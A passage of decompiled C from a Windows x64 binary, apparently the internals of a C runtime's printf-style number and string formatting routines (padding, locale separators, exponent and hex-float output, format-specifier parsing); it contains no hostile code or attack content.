        if ((*(uint *)(param_2 + 1) & 0x2000) == 0) {
          *(undefined1 *)((longlong)&pFVar3->_ptr + (longlong)*(int *)((longlong)param_2 + 0x24)) =
               0x20;
          iVar10 = *(int *)((longlong)param_2 + 0x24);
          iVar5 = *(int *)((longlong)param_2 + 0xc);
        }
        else {
          *(undefined8 *)(puVar9 + -8) = 0x14000335a;
          fputc(0x20,pFVar3);
          iVar10 = *(int *)((longlong)param_2 + 0x24);
          iVar5 = *(int *)((longlong)param_2 + 0xc);
        }
      }
      *(int *)((longlong)param_2 + 0x24) = iVar10 + 1;
    }
    return;
  }
  do {
    _Dst = _Dst + -1;
    if (((uVar11 & 0x4000) == 0) &&
       (iVar5 = *(int *)((longlong)param_2 + 0x24), *(int *)(param_2 + 5) <= iVar5)) {
LAB_1400032ca:
      *(int *)((longlong)param_2 + 0x24) = iVar5 + 1;
    }
    else {
      cVar2 = *_Dst;
      pFVar3 = (FILE *)*param_2;
      if ((uVar11 & 0x2000) == 0) {
        *(char *)((longlong)&pFVar3->_ptr + (longlong)*(int *)((longlong)param_2 + 0x24)) = cVar2;
        iVar5 = *(int *)((longlong)param_2 + 0x24);
        goto LAB_1400032ca;
      }
      *(undefined8 *)(puVar9 + -8) = 0x1400032ff;
      fputc((int)cVar2,pFVar3);
      *(int *)((longlong)param_2 + 0x24) = *(int *)((longlong)param_2 + 0x24) + 1;
    }
    if (pcVar1 == _Dst) goto LAB_14000330d;
    uVar11 = *(uint *)(param_2 + 1);
  } while( true );
}




void FUN_1400034d0(undefined8 *param_1)

{
  char cVar1;
  FILE *_File;
  int iVar2;
  ulonglong uVar3;
  longlong lVar4;
  lconv *plVar5;
  longlong lVar6;
  WCHAR WVar7;
  LPSTR pCVar8;
  LPSTR pCVar9;
  undefined8 auStack_60 [5];
  CHAR aCStack_38 [6];
  WCHAR local_32;
  byte local_30 [8];
  
  if (*(int *)((longlong)param_1 + 0x14) == -3) {
    local_30[0] = 0;
    local_30[1] = 0;
    local_30[2] = 0;
    local_30[3] = 0;
    local_30[4] = 0;
    local_30[5] = 0;
    local_30[6] = 0;
    local_30[7] = 0;
    auStack_60[0] = 0x1400035d1;
    plVar5 = localeconv();
    auStack_60[0] = 0x1400035e6;
    lVar6 = FUN_140007840(&local_32,(byte *)plVar5->decimal_point,0x10,local_30);
    if ((int)lVar6 < 1) {
      local_32 = *(WCHAR *)(param_1 + 3);
    }
    else {
      *(WCHAR *)(param_1 + 3) = local_32;
    }
    *(int *)((longlong)param_1 + 0x14) = (int)lVar6;
    WVar7 = local_32;
  }
  else {
    WVar7 = *(WCHAR *)(param_1 + 3);
  }
  if (WVar7 == L'\0') {
    auStack_60[0] = 0x1400035ad;
    FUN_1400027c0(0x2e,param_1);
    return;
  }
  auStack_60[0] = 0x14000350d;
  uVar3 = FUN_140002640();
  lVar6 = -uVar3;
  local_30[0] = 0;
  local_30[1] = 0;
  local_30[2] = 0;
  local_30[3] = 0;
  local_30[4] = 0;
  local_30[5] = 0;
  local_30[6] = 0;
  local_30[7] = 0;
  *(undefined8 *)((longlong)auStack_60 + lVar6) = 0x140003529;
  lVar4 = FUN_140007590(aCStack_38 + lVar6,WVar7);
  if ((int)lVar4 < 1) {
    *(undefined8 *)((longlong)auStack_60 + lVar6) = 0x14000360d;
    FUN_1400027c0(0x2e,param_1);
  }
  else {
    pCVar8 = aCStack_38 + lVar6;
    do {
      while( true ) {
        pCVar9 = pCVar8 + 1;
        if (((*(uint *)(param_1 + 1) & 0x4000) != 0) ||
           (iVar2 = *(int *)((longlong)param_1 + 0x24), iVar2 < *(int *)(param_1 + 5))) break;
LAB_14000354a:
        *(int *)((longlong)param_1 + 0x24) = iVar2 + 1;
        pCVar8 = pCVar9;
        if (aCStack_38 + (ulonglong)((int)lVar4 - 1) + lVar6 + 1 == pCVar9) {
          return;
        }
      }
      cVar1 = *pCVar8;
      _File = (FILE *)*param_1;
      if ((*(uint *)(param_1 + 1) & 0x2000) == 0) {
        *(char *)((longlong)&_File->_ptr + (longlong)*(int *)((longlong)param_1 + 0x24)) = cVar1;
        iVar2 = *(int *)((longlong)param_1 + 0x24);
        goto LAB_14000354a;
      }
      *(undefined8 *)((longlong)auStack_60 + lVar6) = 0x14000357d;
      fputc((int)cVar1,_File);
      *(int *)((longlong)param_1 + 0x24) = *(int *)((longlong)param_1 + 0x24) + 1;
      pCVar8 = pCVar9;
    } while (aCStack_38 + (ulonglong)((int)lVar4 - 1) + lVar6 + 1 != pCVar9);
  }
  return;
}




void FUN_140003620(int param_1,char *param_2,int param_3,undefined8 *param_4)

{
  char cVar1;
  int iVar2;
  int iVar3;
  uint uVar4;
  
  iVar2 = *(int *)((longlong)param_4 + 0xc);
  if (param_3 < 1) {
    if (iVar2 < 1) {
      if ((iVar2 != 0) || (-1 < *(int *)(param_4 + 2))) goto LAB_1400037a7;
      iVar2 = -*(int *)(param_4 + 2);
      *(int *)((longlong)param_4 + 0xc) = iVar2;
      if ((*(byte *)((longlong)param_4 + 9) & 8) != 0) goto LAB_140003669;
LAB_140003684:
      if (param_1 == 0) {
        uVar4 = *(uint *)(param_4 + 1);
        if ((uVar4 & 0x1c0) != 0) {
          *(int *)((longlong)param_4 + 0xc) = iVar2 + -1;
          if ((iVar2 + -1 != 0) && ((uVar4 & 0x600) == 0)) goto LAB_140003883;
          goto LAB_1400036cf;
        }
        if ((uVar4 & 0x600) == 0) {
          iVar2 = iVar2 + -1;
          goto LAB_140003886;
        }
        goto LAB_1400036f0;
      }
      *(int *)((longlong)param_4 + 0xc) = iVar2 + -1;
      if ((iVar2 + -1 != 0) && ((*(uint *)(param_4 + 1) & 0x600) == 0)) {
LAB_140003883:
        iVar2 = iVar2 + -2;
LAB_140003886:
        *(int *)((longlong)param_4 + 0xc) = iVar2;
        do {
          FUN_1400027c0(0x20,param_4);
          iVar2 = *(int *)((longlong)param_4 + 0xc);
          *(int *)((longlong)param_4 + 0xc) = iVar2 + -1;
        } while (0 < iVar2);
        goto LAB_1400036c3;
      }
    }
    else {
      iVar3 = *(int *)(param_4 + 2);
      iVar2 = iVar2 + -1;
      if (iVar3 < iVar2) goto LAB_14000365c;
LAB_1400037a7:
      *(undefined4 *)((longlong)param_4 + 0xc) = 0xffffffff;
      if (param_1 == 0) goto LAB_1400036cc;
    }
LAB_1400037c0:
    FUN_1400027c0(0x2d,param_4);
  }
  else {
    if (iVar2 < param_3) {
      *(undefined4 *)((longlong)param_4 + 0xc) = 0xffffffff;
      if (((*(byte *)((longlong)param_4 + 9) & 0x10) != 0) && (*(short *)(param_4 + 4) != 0)) {
        iVar2 = -1;
LAB_140003901:
        uVar4 = (param_3 + 2U) / 3;
        iVar3 = (uVar4 - 1) - iVar2;
        if (uVar4 != 1) {
          do {
            if (iVar2 < 1) goto LAB_1400036c3;
            iVar2 = iVar2 + -1;
            *(int *)((longlong)param_4 + 0xc) = iVar2;
          } while (iVar3 + iVar2 != 0);
        }
        goto LAB_140003680;
      }
    }
    else {
      iVar3 = *(int *)(param_4 + 2);
      iVar2 = iVar2 - param_3;
      if (iVar3 < iVar2) {
LAB_14000365c:
        iVar2 = iVar2 - iVar3;
        *(int *)((longlong)param_4 + 0xc) = iVar2;
        if ((iVar3 < 1) && ((*(uint *)(param_4 + 1) & 0x800) == 0)) {
          if ((param_3 < 1) || ((*(uint *)(param_4 + 1) & 0x1000) == 0)) goto LAB_140003684;
        }
        else {
LAB_140003669:
          iVar2 = iVar2 + -1;
          *(int *)((longlong)param_4 + 0xc) = iVar2;
          if ((param_3 < 1) || ((*(byte *)((longlong)param_4 + 9) & 0x10) == 0)) goto LAB_140003680;
        }
LAB_140003977:
        if (*(short *)(param_4 + 4) != 0) goto LAB_140003901;
      }
      else {
        *(undefined4 *)((longlong)param_4 + 0xc) = 0xffffffff;
        iVar2 = -1;
        if ((*(byte *)((longlong)param_4 + 9) & 0x10) != 0) goto LAB_140003977;
      }
LAB_140003680:
      if (0 < iVar2) goto LAB_140003684;
    }
LAB_1400036c3:
    if (param_1 != 0) goto LAB_1400037c0;
LAB_1400036cc:
    uVar4 = *(uint *)(param_4 + 1);
LAB_1400036cf:
    if ((uVar4 & 0x100) == 0) {
      if ((uVar4 & 0x40) != 0) {
        FUN_1400027c0(0x20,param_4);
      }
    }
    else {
      FUN_1400027c0(0x2b,param_4);
    }
  }
LAB_1400036f0:
  if ((0 < *(int *)((longlong)param_4 + 0xc)) && ((*(uint *)(param_4 + 1) & 0x600) == 0x200)) {
    *(int *)((longlong)param_4 + 0xc) = *(int *)((longlong)param_4 + 0xc) + -1;
    do {
      FUN_1400027c0(0x30,param_4);
      iVar2 = *(int *)((longlong)param_4 + 0xc);
      *(int *)((longlong)param_4 + 0xc) = iVar2 + -1;
    } while (0 < iVar2);
  }
  if (param_3 < 1) {
    FUN_1400027c0(0x30,param_4);
    iVar2 = *(int *)(param_4 + 2);
    if ((0 < iVar2) || ((*(byte *)((longlong)param_4 + 9) & 8) != 0)) goto LAB_140003838;
    if (param_3 == 0) goto LAB_140003779;
  }
  else {
    while( true ) {
      cVar1 = *param_2;
      iVar2 = 0x30;
      if (cVar1 != '\0') {
        param_2 = param_2 + 1;
        iVar2 = (int)cVar1;
      }
      FUN_1400027c0(iVar2,param_4);
      param_3 = param_3 + -1;
      if (param_3 == 0) break;
      if ((((*(byte *)((longlong)param_4 + 9) & 0x10) != 0) && (*(short *)(param_4 + 4) != 0)) &&
         ((uint)(param_3 * -0x55555555) < 0x55555556)) {
        FUN_140002820((longlong)(param_4 + 4),1,param_4);
      }
    }
    iVar2 = *(int *)(param_4 + 2);
    if (0 < iVar2) {
      FUN_1400034d0(param_4);
      goto LAB_140003803;
    }
    param_3 = 0;
    if ((*(byte *)((longlong)param_4 + 9) & 8) == 0) {
LAB_140003779:
      *(int *)(param_4 + 2) = iVar2 + -1;
      return;
    }
LAB_140003838:
    FUN_1400034d0(param_4);
    if (param_3 == 0) goto LAB_140003803;
    iVar2 = *(int *)(param_4 + 2);
  }
  *(int *)(param_4 + 2) = iVar2 + param_3;
  do {
    FUN_1400027c0(0x30,param_4);
    param_3 = param_3 + 1;
  } while (param_3 != 0);
LAB_140003803:
  while (iVar2 = *(int *)(param_4 + 2), *(int *)(param_4 + 2) = iVar2 + -1, 0 < iVar2) {
    cVar1 = *param_2;
    iVar2 = 0x30;
    if (cVar1 != '\0') {
      param_2 = param_2 + 1;
      iVar2 = (int)cVar1;
    }
    FUN_1400027c0(iVar2,param_4);
  }
  return;
}




void FUN_140003a00(int param_1,char *param_2,int param_3,undefined8 *param_4)

{
  uint uVar1;
  ulonglong uVar2;
  int iVar3;
  int iVar4;
  
  iVar4 = 1;
  iVar3 = param_3 + -1;
  uVar2 = (ulonglong)iVar3;
  while (iVar3 = iVar3 / 10, iVar3 != 0) {
    iVar4 = iVar4 + 1;
  }
  iVar3 = *(int *)((longlong)param_4 + 0x2c);
  if (iVar3 == -1) {
    *(undefined4 *)((longlong)param_4 + 0x2c) = 2;
    iVar3 = 2;
  }
  if (iVar3 <= iVar4) {
    iVar3 = iVar4;
  }
  iVar4 = *(int *)((longlong)param_4 + 0xc) - (iVar3 + 2);
  if (*(int *)((longlong)param_4 + 0xc) <= iVar3 + 2) {
    iVar4 = -1;
  }
  *(int *)((longlong)param_4 + 0xc) = iVar4;
  FUN_140003620(param_1,param_2,1,param_4);
  uVar1 = *(uint *)(param_4 + 1);
  *(undefined4 *)(param_4 + 2) = *(undefined4 *)((longlong)param_4 + 0x2c);
  *(uint *)(param_4 + 1) = uVar1 | 0x1c0;
  FUN_1400027c0(uVar1 & 0x20 | 0x45,param_4);
  *(int *)((longlong)param_4 + 0xc) = *(int *)((longlong)param_4 + 0xc) + iVar3 + 1;
  FUN_140003120(uVar2,param_4);
  return;
}




void FUN_140003ae0(undefined1 (*param_1) [10],undefined8 *param_2)

{
  char *pcVar1;
  uint uVar2;
  undefined1 local_38 [2] [10];
  uint local_20;
  uint local_1c;
  
  local_38[0] = *param_1;
  if (*(int *)(param_2 + 2) < 0) {
    *(undefined4 *)(param_2 + 2) = 6;
    uVar2 = 7;
  }
  else {
    uVar2 = *(int *)(param_2 + 2) + 1;
  }
  pcVar1 = (char *)FUN_1400026d0(2,(ulonglong *)local_38,uVar2,&local_1c,&local_20);
  if (local_1c == 0xffff8000) {
    FUN_140002b60(local_20,(longlong)pcVar1,param_2);
    FUN_140004d50((longlong)pcVar1);
    return;
  }
  FUN_140003a00(local_20,pcVar1,local_1c,param_2);
  FUN_140004d50((longlong)pcVar1);
  return;
}




void FUN_140003b80(undefined1 (*param_1) [10],undefined8 *param_2)

{
  int iVar1;
  char *pcVar2;
  int iVar3;
  uint uVar4;
  undefined1 local_38 [2] [10];
  uint local_20;
  uint local_1c;
  
  uVar4 = *(uint *)(param_2 + 2);
  local_38[0] = *param_1;
  if ((int)uVar4 < 0) {
    *(undefined4 *)(param_2 + 2) = 6;
    uVar4 = 6;
  }
  pcVar2 = (char *)FUN_1400026d0(3,(ulonglong *)local_38,uVar4,&local_1c,&local_20);
  if (local_1c == 0xffff8000) {
    FUN_140002b60(local_20,(longlong)pcVar2,param_2);
  }
  else {
    FUN_140003620(local_20,pcVar2,local_1c,param_2);
    iVar1 = *(int *)((longlong)param_2 + 0xc);
    while( true ) {
      *(int *)((longlong)param_2 + 0xc) = iVar1 + -1;
      if (iVar1 < 1) break;
      if (((*(uint *)(param_2 + 1) & 0x4000) != 0) ||
         (iVar3 = *(int *)((longlong)param_2 + 0x24), iVar1 = iVar1 + -1,
         iVar3 < *(int *)(param_2 + 5))) {
        if ((*(uint *)(param_2 + 1) & 0x2000) == 0) {
          *(undefined1 *)
           ((longlong)&((FILE *)*param_2)->_ptr + (longlong)*(int *)((longlong)param_2 + 0x24)) =
               0x20;
          iVar3 = *(int *)((longlong)param_2 + 0x24);
          iVar1 = *(int *)((longlong)param_2 + 0xc);
        }
        else {
          fputc(0x20,(FILE *)*param_2);
          iVar3 = *(int *)((longlong)param_2 + 0x24);
          iVar1 = *(int *)((longlong)param_2 + 0xc);
        }
      }
      *(int *)((longlong)param_2 + 0x24) = iVar3 + 1;
    }
  }
  FUN_140004d50((longlong)pcVar2);
  return;
}




void FUN_140003c60(undefined1 (*param_1) [10],undefined8 *param_2)

{
  int iVar1;
  char *_Str;
  size_t sVar2;
  uint uVar3;
  undefined1 local_48 [2] [10];
  uint local_30;
  uint local_2c [3];
  
  uVar3 = *(uint *)(param_2 + 2);
  local_48[0] = *param_1;
  if ((int)uVar3 < 0) {
    *(undefined4 *)(param_2 + 2) = 6;
    uVar3 = 6;
  }
  else if (uVar3 == 0) {
    *(undefined4 *)(param_2 + 2) = 1;
    uVar3 = 1;
  }
  _Str = (char *)FUN_1400026d0(2,(ulonglong *)local_48,uVar3,local_2c,&local_30);
  if (local_2c[0] == 0xffff8000) {
    FUN_140002b60(local_30,(longlong)_Str,param_2);
  }
  else if (((int)local_2c[0] < -3) || (*(int *)(param_2 + 2) < (int)local_2c[0])) {
    if ((*(uint *)(param_2 + 1) & 0x800) == 0) {
      sVar2 = strlen(_Str);
      iVar1 = (int)sVar2;
    }
    else {
      iVar1 = *(int *)(param_2 + 2);
    }
    *(int *)(param_2 + 2) = iVar1 + -1;
    FUN_140003a00(local_30,_Str,local_2c[0],param_2);
  }
  else {
    if ((*(uint *)(param_2 + 1) & 0x800) == 0) {
      sVar2 = strlen(_Str);
      iVar1 = (int)sVar2 - local_2c[0];
      *(int *)(param_2 + 2) = iVar1;
      if ((iVar1 < 0) && (0 < *(int *)((longlong)param_2 + 0xc))) {
        *(int *)((longlong)param_2 + 0xc) = iVar1 + *(int *)((longlong)param_2 + 0xc);
      }
    }
    else {
      *(uint *)(param_2 + 2) = *(int *)(param_2 + 2) - local_2c[0];
    }
    FUN_140003620(local_30,_Str,local_2c[0],param_2);
    while (iVar1 = *(int *)((longlong)param_2 + 0xc), *(int *)((longlong)param_2 + 0xc) = iVar1 + -1
          , 0 < iVar1) {
      FUN_1400027c0(0x20,param_2);
    }
  }
  FUN_140004d50((longlong)_Str);
  return;
}




void FUN_140003dc0(ulonglong param_1,short param_2,undefined8 *param_3)

{
  char cVar1;
  byte bVar2;
  uint uVar3;
  int iVar4;
  int iVar5;
  ulonglong uVar6;
  byte *pbVar7;
  short sVar8;
  int iVar9;
  uint uVar10;
  int iVar11;
  ulonglong uVar12;
  int iVar13;
  short local_5a;
  byte local_58;
  byte local_57 [31];
  
  uVar10 = *(uint *)(param_3 + 2);
  cVar1 = (char)uVar10;
  if ((param_2 == 0) && (param_1 == 0)) {
    if (uVar10 < 0xf) {
      uVar12 = 0;
      sVar8 = 0;
      uVar6 = 4L << (('\x0e' - cVar1) * '\x04' & 0x3fU);
LAB_140003efb:
      param_1 = uVar6 * 2 >> (('\x0f' - cVar1) * '\x04' & 0x3fU);
      if ((param_1 == 0) && (uVar10 == 0)) goto LAB_140003f19;
      goto LAB_140003ecc;
    }
    if (0 < (int)uVar10) {
      uVar12 = 0;
      sVar8 = 0;
      param_1 = 0;
      iVar5 = 0x10;
      goto LAB_140003e0d;
    }
    uVar10 = *(uint *)(param_3 + 1);
    uVar12 = 0;
    sVar8 = 0;
LAB_140003f21:
    pbVar7 = &local_58;
    if ((uVar10 & 0x800) != 0) {
LAB_140003f2d:
      local_58 = 0x2e;
      pbVar7 = local_57;
    }
    iVar5 = *(int *)((longlong)param_3 + 0xc);
    *pbVar7 = 0x30;
    pbVar7 = pbVar7 + 1;
  }
  else {
    sVar8 = param_2 + -3;
    if (uVar10 < 0xf) {
      uVar6 = (4L << (('\x0e' - cVar1) * '\x04' & 0x3fU)) + (param_1 >> 1);
      if (-1 < (longlong)uVar6) {
        uVar12 = (ulonglong)sVar8;
        goto LAB_140003efb;
      }
      sVar8 = param_2 + 1;
      uVar12 = (ulonglong)sVar8;
      param_1 = (uVar6 >> 3) >> (('\x0f' - cVar1) * '\x04' & 0x3fU);
LAB_140003ecc:
      iVar5 = uVar10 + 1;
    }
    else {
      uVar12 = (ulonglong)sVar8;
      iVar5 = 0x10;
      if ((param_1 == 0) && ((int)uVar10 < 1)) {
LAB_140003f19:
        uVar10 = *(uint *)(param_3 + 1);
        goto LAB_140003f21;
      }
    }
LAB_140003e0d:
    uVar10 = *(uint *)(param_3 + 1);
    pbVar7 = &local_58;
    do {
      uVar3 = (uint)param_1 & 0xf;
      cVar1 = (char)uVar3;
      if (iVar5 == 1) {
        if (((&local_58 < pbVar7) || ((uVar10 & 0x800) != 0)) || (0 < *(int *)(param_3 + 2))) {
          *pbVar7 = 0x2e;
          pbVar7 = pbVar7 + 1;
          goto LAB_140003e75;
        }
        if ((param_1 & 0xf) == 0) {
          if (*(int *)(param_3 + 2) == 0) {
            *pbVar7 = 0x30;
            pbVar7 = pbVar7 + 1;
          }
          break;
        }
LAB_140003e79:
        if (uVar3 < 10) {
LAB_140003e40:
          bVar2 = cVar1 + 0x30;
        }
        else {
          bVar2 = cVar1 + 0x37U | (byte)uVar10 & 0x20;
        }
        *pbVar7 = bVar2;
        pbVar7 = pbVar7 + 1;
      }
      else {
        if (0 < *(int *)(param_3 + 2)) {
          *(int *)(param_3 + 2) = *(int *)(param_3 + 2) + -1;
        }
LAB_140003e75:
        if ((param_1 & 0xf) != 0) goto LAB_140003e79;
        if ((&local_58 < pbVar7) || (-1 < *(int *)(param_3 + 2))) goto LAB_140003e40;
      }
      param_1 = param_1 >> 4;
      iVar5 = iVar5 + -1;
    } while (iVar5 != 0);
    if (pbVar7 == &local_58) {
      if (*(int *)(param_3 + 2) < 1) goto LAB_140003f21;
      goto LAB_140003f2d;
    }
    iVar5 = *(int *)((longlong)param_3 + 0xc);
  }
  iVar13 = 2;
  if (0 < iVar5) {
    iVar13 = 2;
    iVar9 = (int)pbVar7 - (int)&local_58;
    if (0 < *(int *)(param_3 + 2)) {
      iVar9 = *(int *)(param_3 + 2) + iVar9;
    }
    iVar4 = (iVar9 + 6) - (uint)((uVar10 & 0x1c0) == 0);
    iVar9 = ((int)sVar8 / 10 + (int)((longlong)sVar8 >> 0x3f)) - ((int)sVar8 >> 0x1f);
    iVar11 = iVar4;
    if (iVar9 != 0) {
      do {
        iVar11 = iVar11 + 1;
        iVar9 = iVar9 / 10;
      } while (iVar9 != 0);
      iVar13 = (int)(short)(((short)iVar11 - (short)iVar4) + 2);
    }
    if (iVar11 < iVar5) {
      iVar5 = iVar5 - iVar11;
      if ((uVar10 & 0x600) == 0) {
        *(int *)((longlong)param_3 + 0xc) = iVar5 + -1;
        do {
          FUN_1400027c0(0x20,param_3);
          iVar5 = *(int *)((longlong)param_3 + 0xc);
          *(int *)((longlong)param_3 + 0xc) = iVar5 + -1;
        } while (0 < iVar5);
        uVar10 = *(uint *)(param_3 + 1);
        goto joined_r0x000140003f53;
      }
    }
    else {
      iVar5 = -1;
    }
    *(int *)((longlong)param_3 + 0xc) = iVar5;
  }
joined_r0x000140003f53:
  if ((uVar10 & 0x80) == 0) {
    if ((uVar10 & 0x100) == 0) {
      if ((uVar10 & 0x40) != 0) {
        FUN_1400027c0(0x20,param_3);
      }
    }
    else {
      FUN_1400027c0(0x2b,param_3);
    }
  }
  else {
    FUN_1400027c0(0x2d,param_3);
  }
  FUN_1400027c0(0x30,param_3);
  FUN_1400027c0(*(uint *)(param_3 + 1) & 0x20 | 0x58,param_3);
  if ((0 < *(int *)((longlong)param_3 + 0xc)) && ((*(byte *)((longlong)param_3 + 9) & 2) != 0)) {
    *(int *)((longlong)param_3 + 0xc) = *(int *)((longlong)param_3 + 0xc) + -1;
    do {
      FUN_1400027c0(0x30,param_3);
      iVar5 = *(int *)((longlong)param_3 + 0xc);
      *(int *)((longlong)param_3 + 0xc) = iVar5 + -1;
    } while (0 < iVar5);
  }
  if (&local_58 < pbVar7) {
    do {
      iVar5 = (int)(char)pbVar7[-1];
      pbVar7 = pbVar7 + -1;
      if (iVar5 == 0x2e) {
        FUN_1400034d0(param_3);
      }
      else if (iVar5 == 0x2c) {
        local_5a = *(short *)(param_3 + 4);
        if (local_5a != 0) {
          FUN_140002820((longlong)&local_5a,1,param_3);
        }
      }
      else {
        FUN_1400027c0(iVar5,param_3);
      }
    } while (pbVar7 != &local_58);
  }
  while (iVar5 = *(int *)(param_3 + 2), *(int *)(param_3 + 2) = iVar5 + -1, 0 < iVar5) {
    FUN_1400027c0(0x30,param_3);
  }
  FUN_1400027c0(*(uint *)(param_3 + 1) & 0x20 | 0x50,param_3);
  *(int *)((longlong)param_3 + 0xc) = *(int *)((longlong)param_3 + 0xc) + iVar13;
  *(uint *)(param_3 + 1) = *(uint *)(param_3 + 1) | 0x1c0;
  FUN_140003120(uVar12,param_3);
  return;
}




/* WARNING: Type propagation algorithm not settling */

int FUN_140004280(uint param_1,FILE *param_2,int param_3,byte *param_4,ulonglong *param_5)

{
  int iVar1;
  longlong *plVar2;
  ulonglong uVar3;
  int extraout_EAX;
  int *piVar4;
  char *pcVar5;
  lconv *plVar6;
  longlong lVar7;
  size_t sVar8;
  uint uVar9;
  int iVar10;
  ulonglong uVar11;
  byte bVar12;
  ushort uVar13;
  uint uVar14;
  ulonglong *puVar15;
  undefined1 (*pauVar16) [10];
  byte *pbVar17;
  uint uVar18;
  ushort uVar19;
  uint *puVar20;
  int iVar21;
  wchar_t *_Str;
  byte *pbVar22;
  ulonglong local_c8;
  ushort uStack_c0;
  undefined1 local_a8 [3] [10];
  WCHAR local_8a;
  ulonglong local_88 [2];
  FILE *local_78;
  uint local_70;
  uint local_6c;
  uint auStack_68 [2];
  undefined2 local_60;
  int local_5c;
  WCHAR local_58;
  int local_54;
  int local_50;
  undefined4 local_4c;
  
  piVar4 = _errno();
  uVar18 = param_1 & 0x6000;
  local_50 = param_3;
  local_60 = 0;
  iVar1 = *piVar4;
  auStack_68[0] = 0xffffffff;
  auStack_68[1] = 0xfffffffd;
  local_58 = L'\0';
  uVar9 = (uint)(char)*param_4;
  local_6c = 0xffffffff;
  local_5c = 0;
  local_54 = 0;
  local_4c = 0xffffffff;
  if (uVar9 == 0) {
    return 0;
  }
  uVar14 = uVar9;
  local_78 = param_2;
  local_70 = uVar18;
LAB_140004359:
  iVar21 = local_54;
  pbVar22 = param_4 + 1;
  if (uVar9 == 0x25) {
    bVar12 = *pbVar22;
    local_6c = 0xffffffff;
    auStack_68[0] = 0xffffffff;
    if (bVar12 == 0) {
      return local_54;
    }
    iVar21 = 0;
    uVar9 = 0;
    pbVar17 = pbVar22;
    puVar20 = &local_6c;
    local_70 = uVar18;
    do {
      param_4 = pbVar17 + 1;
      iVar10 = (int)(char)bVar12;
      switch(bVar12) {
      case 0x20:
        if (uVar9 != 0) goto LAB_1400043f0;
        bVar12 = pbVar17[1];
        local_70 = local_70 | 0x40;
        break;
      default:
        if ((9 < (byte)(bVar12 - 0x30)) || (3 < uVar9)) {
LAB_1400045ba:
          FUN_1400027c0(0x25,&local_78);
          param_4 = pbVar22;
          goto LAB_140004346;
        }
        if (uVar9 == 0) {
          uVar9 = 1;
        }
        else {
LAB_140004a9f:
          if (uVar9 == 2) {
            uVar9 = 3;
          }
        }
        if (puVar20 != (uint *)0x0) {
          if ((int)*puVar20 < 0) {
            bVar12 = pbVar17[1];
            *puVar20 = iVar10 - 0x30;
            break;
          }
          *puVar20 = iVar10 + -0x30 + *puVar20 * 10;
        }
LAB_1400043f0:
        bVar12 = pbVar17[1];
        break;
      case 0x23:
        if (uVar9 != 0) goto LAB_1400043f0;
        bVar12 = pbVar17[1];
        local_70 = local_70 | 0x800;
        break;
      case 0x25:
        goto switchD_14000439a_caseD_25;
      case 0x27:
        if (uVar9 != 0) goto LAB_1400043f0;
        local_70 = local_70 | 0x1000;
        local_88[0] = local_88[0] & 0xffffffff00000000;
        plVar6 = localeconv();
        lVar7 = FUN_140007840(&local_8a,(byte *)plVar6->thousands_sep,0x10,(byte *)local_88);
        if (0 < (int)lVar7) {
          local_58 = local_8a;
        }
        bVar12 = pbVar17[1];
        local_5c = (int)lVar7;
        break;
      case 0x2a:
        if (puVar20 == (uint *)0x0) {
LAB_140004798:
          bVar12 = pbVar17[1];
          uVar9 = 4;
        }
        else if ((uVar9 & 0xfffffffd) == 0) {
          uVar11 = *param_5;
          param_5 = param_5 + 1;
          *puVar20 = (uint)uVar11;
          if ((int)(uint)uVar11 < 0) {
            if (uVar9 != 0) {
              bVar12 = pbVar17[1];
              puVar20 = (uint *)0x0;
              auStack_68[0] = 0xffffffff;
              uVar9 = 2;
              break;
            }
            local_70 = local_70 | 0x400;
            local_6c = -local_6c;
          }
          bVar12 = pbVar17[1];
          puVar20 = (uint *)0x0;
        }
        else {
          bVar12 = pbVar17[1];
          puVar20 = (uint *)0x0;
          uVar9 = 4;
        }
        break;
      case 0x2b:
        if (uVar9 != 0) goto LAB_1400043f0;
        bVar12 = pbVar17[1];
        local_70 = local_70 | 0x100;
        break;
      case 0x2d:
        if (uVar9 != 0) goto LAB_1400043f0;
        bVar12 = pbVar17[1];
        local_70 = local_70 | 0x400;
        break;
      case 0x2e:
        if (1 < uVar9) goto LAB_140004798;
        bVar12 = pbVar17[1];
        auStack_68[0] = 0;
        puVar20 = auStack_68;
        uVar9 = 2;
        break;
      case 0x30:
        if (uVar9 != 0) {
          if (uVar9 < 4) {
            iVar10 = 0x30;
            goto LAB_140004a9f;
          }
          goto LAB_1400045ba;
        }
        bVar12 = pbVar17[1];
        local_70 = local_70 | 0x200;
        break;
      case 0x41:
        puVar15 = (ulonglong *)*param_5;
        if ((local_70 & 4) != 0) goto LAB_1400045f9;
LAB_1400047d2:
        uVar9 = (uint)puVar15;
        uVar14 = (uint)((ulonglong)puVar15 >> 0x20);
        if (-1 < (int)(0x7ff00000 - ((-uVar9 | uVar9) >> 0x1f | uVar14 & 0x7fffffff))) {
          local_c8 = SUB108((float10)(double)puVar15,0);
          uStack_c0 = (ushort)((unkuint10)(float10)(double)puVar15 >> 0x40);
          if ((short)uStack_c0 < 0) {
            local_70 = local_70 | 0x80;
          }
          if ((!((uVar14 & 0x7ff00000) != 0x7ff00000 ||
                (((ulonglong)puVar15 & 0xfffff00000000) != 0 || uVar9 != 0))) &&
             (!((((ulonglong)puVar15 & 0xfffff00000000) == 0 && uVar9 == 0) &&
               ((ulonglong)puVar15 & 0x7ff0000000000000) == 0))) {
            FUN_140002b60(uStack_c0 & 0x8000,0x14000940a,&local_78);
            goto LAB_140004700;
          }
          uVar13 = uStack_c0 & 0x7fff;
          if ((uStack_c0 & 0x7fff) == 0) {
LAB_140004c04:
            if (local_c8 != 0) {
              uVar13 = 0xfc05;
            }
          }
          else {
            if (uVar13 < 0x3c01) {
              local_c8 = local_c8 >> ((byte)(0x3c01 - uVar13) & 0x3f);
              uVar13 = (0x3c01 - uVar13) + uVar13;
            }
            else if ((uStack_c0 & 0x7fff) == 0) goto LAB_140004c04;
            uVar13 = uVar13 + 0xc004;
          }
          local_c8 = local_c8 >> 3;
          goto LAB_140004a3f;
        }
LAB_140004aaf:
        FUN_140002b60(0,0x140009406,&local_78);
        goto LAB_140004700;
      case 0x43:
        goto LAB_140004873;
      case 0x45:
        pauVar16 = (undefined1 (*) [10])*param_5;
        if ((local_70 & 4) != 0) goto LAB_140004748;
LAB_1400048a5:
        local_a8[0] = (undefined1  [10])(float10)(double)pauVar16;
        FUN_140003ae0(local_a8,&local_78);
        goto LAB_140004700;
      case 0x46:
        pauVar16 = (undefined1 (*) [10])*param_5;
        if ((local_70 & 4) != 0) goto LAB_140004720;
LAB_1400048cf:
        local_a8[0] = (undefined1  [10])(float10)(double)pauVar16;
        FUN_140003b80(local_a8,&local_78);
        goto LAB_140004700;
      case 0x47:
        pauVar16 = (undefined1 (*) [10])*param_5;
